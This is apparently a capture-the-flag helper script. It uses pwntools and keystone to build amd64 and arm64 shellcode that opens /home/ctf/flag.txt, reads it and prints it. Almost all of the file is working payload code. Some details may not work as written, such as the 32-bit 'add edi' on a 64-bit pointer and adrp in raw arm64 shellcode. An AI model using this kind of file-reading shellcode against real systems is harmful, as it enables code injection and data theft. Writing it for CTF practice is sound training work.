#!/usr/bin/env python3
"""
Shellcode generator using pwntools to read /home/ctf/flag.txt and print it out.
Generates shellcode for amd64 and arm64 architectures.
"""

import keystone as ks
from pwn import asm


def generate_catflag_shellcode(arch):
    """
    Generate shellcode to read and print /home/ctf/flag.txt

    Args:
        arch: 'amd64' or 'arm64'

    Returns:
        bytes: The shellcode
    """
    if arch == 'amd64':
        # AMD64 shellcode to open, read, and print /home/ctf/flag.txt
        shellcode = asm('''
            /* open("/home/ctf/flag.txt", O_RDONLY) */
            call get_pc
        get_pc:
            pop rdi
            add edi, offset filename - get_pc

            xor esi, esi              /* flags = O_RDONLY */
            mov eax, 2                /* syscall number for open */
            syscall

            /* save file descriptor */
            mov r15, rax
            mov rdi, rax

            /* read(fd, buffer, size) */
            mov rsi, rsp
            sub rsp, 256
            mov edx, 256              /* size */
            mov eax, 0                /* syscall number for read */
            syscall
            mov r15, rax              /* save bytes read */

            /* write(stdout, buffer, nbytes) */
            mov rdi, 1                /* stdout */
            mov rdx, r15              /* bytes read */
            mov rsi, rsp
            add rsi, 256
            mov eax, 1                /* syscall number for write */
            syscall

            /* exit(0) */
            xor edi, edi
            mov eax, 60               /* syscall number for exit */
            syscall

            nop
            nop
        filename:
            .string "/home/ctf/flag.txt"
        ''', arch='amd64')

    elif arch == 'arm64':
        # ARM64 shellcode using keystone directly with proper addressing
        shellcode = generate_arm64_keystone()

    else:
        raise ValueError(f"Unsupported architecture: {arch}")

    return shellcode


def generate_arm64_keystone():
    """Generate ARM64 shellcode using keystone engine directly."""

    # Initialize keystone for ARM64
    ks_inst = ks.Ks(ks.KS_ARCH_ARM64, ks.KS_MODE_LITTLE_ENDIAN)

    # ARM64 shellcode using adrp for PC-relative addressing
    # Syscall numbers: open=56, read=63, write=64, exit=93
    shellcode_asm = """
    # Get address of filename using adrp+add
    adrp x0, filename
    add x0, x0, :lo12:filename

    # open(file, O_RDONLY, 0)
    mov x1, xzr
    mov x2, xzr
    mov w8, 56
    svc #0

    # save fd
    mov x19, x0

    # read(fd, buffer, count)
    mov x0, x19
    add x1, sp, 256
    mov x2, 256
    mov w8, 63
    svc #0

    # save bytes
    mov x20, x0

    # write(stdout, buffer, count)
    mov x0, 1
    add x1, sp, 256
    mov x2, x20
    mov w8, 64
    svc #0

    # exit(0)
    mov x0, xzr
    mov w8, 93
    svc #0

    # Filename embedded here (aligned to 8 bytes)
    .balign 8
    filename:
    .ascii "/home/ctf/flag.txt"
    .byte 0
    """

    try:
        encoding, count = ks_inst.asm(shellcode_asm)
        if encoding:
            print(f"ARM64 assembled: {count} instructions")
            return bytes(encoding)
    except Exception as e:
        print(f"Keystone error: {e}")

    return b''


def main():
    """Generate shellcode files for both architectures."""

    # Generate amd64 shellcode
    print("Generating amd64 shellcode...")
    shellcode_amd64 = generate_catflag_shellcode('amd64')

    with open('catflag.amd64', 'wb') as f:
        f.write(shellcode_amd64)
    print(f"Written amd64 shellcode to catflag.amd64 ({len(shellcode_amd64)} bytes)")

    # Generate arm64 shellcode
    print("Generating arm64 shellcode...")
    shellcode_arm64 = generate_catflag_shellcode('arm64')

    with open('catflag.arm64', 'wb') as f:
        f.write(shellcode_arm64)
    print(f"Written arm64 shellcode to catflag.arm64 ({len(shellcode_arm64)} bytes)")

    print("Done!")


if __name__ == '__main__':
    main()
